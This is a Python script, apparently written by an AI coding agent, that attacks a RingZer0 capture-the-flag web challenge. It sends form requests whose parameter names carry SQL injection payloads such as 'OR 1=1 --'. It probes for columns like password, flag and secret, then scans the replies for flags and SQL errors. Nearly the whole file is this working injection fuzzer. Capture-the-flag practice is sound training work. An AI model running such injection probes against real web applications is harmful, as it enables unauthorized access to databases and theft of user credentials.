#!/usr/bin/env python3
import html
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10357/"


def clean(s):
    s = re.sub(r"<script.*?</script>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<style.*?</style>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", html.unescape(s)).strip()


def post_raw(pairs):
    body = urllib.parse.urlencode(pairs).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-farmer2-keyinj/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.status, r.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace")


def main():
    keys = [
        "user##id",
        "user##id`",
        "user##id)",
        "user##id OR 1=1",
        "user##id) OR 1=1 -- ",
        "user##id` OR 1=1 -- ",
        "user##organization",
        "user##organization) OR 1=1 -- ",
        "user##password",
        "user##password) OR 1=1 -- ",
        "user_attribute##region",
        "user_attribute##region) OR 1=1 -- ",
        "user_attribute##value",
        "user_attribute##value) OR 1=1 -- ",
        "user_attribute##attribute",
        "user_attribute##name",
        "user_attribute##flag",
        "user_attribute##secret",
        "users##login",
        "users##password",
        "farmer##login",
        "farmer##password",
    ]
    for key in keys:
        status, text = post_raw([("search", "search"), (key, "%")])
        c = clean(text)
        names = [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]
        flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
        interesting = status != 200 or flags or "Warning" in c or "SQL" in c or "error" in c.lower() or len(names) not in (0, 20)
        print(f"\n=== key={key!r} status={status} cards={len(names)} flags={flags} interesting={interesting}")
        print(c[:1600])


if __name__ == "__main__":
    main()
